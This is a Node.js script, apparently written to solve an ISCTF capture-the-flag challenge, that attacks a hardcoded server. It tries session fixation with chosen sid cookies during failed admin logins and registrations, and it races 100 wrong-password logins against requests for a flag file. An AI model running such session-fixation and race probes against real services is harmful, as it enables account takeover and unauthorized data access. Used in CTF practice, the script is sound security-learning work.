// probe69: 会话固定 / 失败路径建会话 / 竞态
import http from 'node:http';

const HOST = '110.42.47.164';
const PORT = Number(process.argv[2] || 32073);

const raw = (path, { method = 'GET', headers = {}, body = null } = {}) =>
  new Promise((resolve, reject) => {
    const req = http.request({ host: HOST, port: PORT, path, method, headers }, (res) => {
      let d = '';
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, text: d, h: res.headers }));
    });
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });

const jpost = (p, obj, extra = {}) =>
  raw(p, { method: 'POST', headers: { 'content-type': 'application/json', ...extra }, body: JSON.stringify(obj) });

const hex = () => Array.from({ length: 32 }, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');

const probe = async (sid) => {
  const me = await raw('/api/me', { headers: { cookie: `sid=${sid}` } });
  const cos = await raw('/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: `sid=${sid}` } });
  return { me: me.status, meT: me.text.trim(), cos: cos.status, cosT: cos.text };
};

(async () => {
  console.log(`target ${HOST}:${PORT}`);

  console.log('\n=== 1) 会话固定：cookie sid=X + register 已存在用户名(admin)');
  for (const un of ['admin', 'administrator', 'root', 'coinsheep']) {
    const X = hex();
    const r = await jpost('/api/register', { username: un, password: 'WrongPass!' }, { cookie: `sid=${X}` });
    const p = await probe(X);
    console.log(`  ${un.padEnd(14)} reg=${r.status} sc=${(r.h['set-cookie'] || []).length} -> me=${p.me} ${p.meT} cos=${p.cos}/${p.cosT.length}`);
    if (p.cosT.includes('ISCTF')) console.log('\n%%%% FLAG %%%%\n' + p.cosT);
  }

  console.log('\n=== 2) 会话固定：cookie sid=X + login admin 错密码');
  for (const un of ['admin', 'administrator', 'root', 'coinsheep', 'isctf', 'owner', 'webmaster', 'master']) {
    const X = hex();
    const r = await jpost('/api/login', { username: un, password: 'WrongPass!' }, { cookie: `sid=${X}` });
    const p = await probe(X);
    console.log(`  ${un.padEnd(14)} login=${r.status} sc=${(r.h['set-cookie'] || []).length} -> me=${p.me} ${p.meT} cos=${p.cos}/${p.cosT.length}`);
    if (p.cosT.includes('ISCTF')) console.log('\n%%%% FLAG %%%%\n' + p.cosT);
  }

  console.log('\n=== 3) 失败 login 是否下发任何 Set-Cookie（含空 sid）');
  for (const un of ['admin', 'nouser_zzz']) {
    const r = await jpost('/api/login', { username: un, password: 'x' });
    console.log(`  ${un.padEnd(12)} ${r.status} sc=${JSON.stringify(r.h['set-cookie'] || [])}`);
  }

  console.log('\n=== 4) 登录自己账号时是否沿用客户端 sid');
  const u = 'p69' + Math.random().toString(36).slice(2, 8);
  await jpost('/api/register', { username: u, password: 'Passw0rd!' });
  const X = hex();
  const r4 = await jpost('/api/login', { username: u, password: 'Passw0rd!' }, { cookie: `sid=${X}` });
  const sc4 = (r4.h['set-cookie'] || []).join(';').match(/sid=([0-9a-f]*)/);
  console.log(`  login=${r4.status} issued=${sc4 ? sc4[1] : 'none'} clientSid=${X} same=${sc4 && sc4[1] === X}`);
  console.log(`  client sid usable? me=${(await probe(X)).me}`);

  console.log('\n=== 5) 竞态：错密码 login(admin) 与 /cos 同瞬发（100 轮）');
  const racers = [];
  for (let i = 0; i < 100; i++) {
    const Y = hex();
    racers.push((async () => {
      const l = jpost('/api/login', { username: 'admin', password: 'x' }, { cookie: `sid=${Y}` });
      const c = raw('/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: `sid=${Y}` } });
      const [lr, cr] = await Promise.all([l, c]);
      return { ls: lr.status, cs: cr.status, ct: cr.text, sc: (lr.h['set-cookie'] || []) };
    })());
  }
  const out = await Promise.all(racers);
  const stat = {};
  out.forEach((o) => { const k = `${o.ls}/${o.cs}`; stat[k] = (stat[k] || 0) + 1; });
  console.log('  ' + JSON.stringify(stat));
  const win = out.find((o) => o.ct.includes('ISCTF'));
  if (win) console.log('\n%%%% FLAG %%%%\n' + win.ct);

  console.log('\n=== 6) login 成功后立刻 /cos（用新 sid）');
  const r6 = await jpost('/api/login', { username: u, password: 'Passw0rd!' });
  const s6 = (r6.h['set-cookie'] || []).join(';').match(/sid=([0-9a-f]+)/)?.[1];
  const p6 = await probe(s6);
  console.log(`  me=${p6.me} ${p6.meT} cos=${p6.cos}/${p6.cosT.length}`);
})();
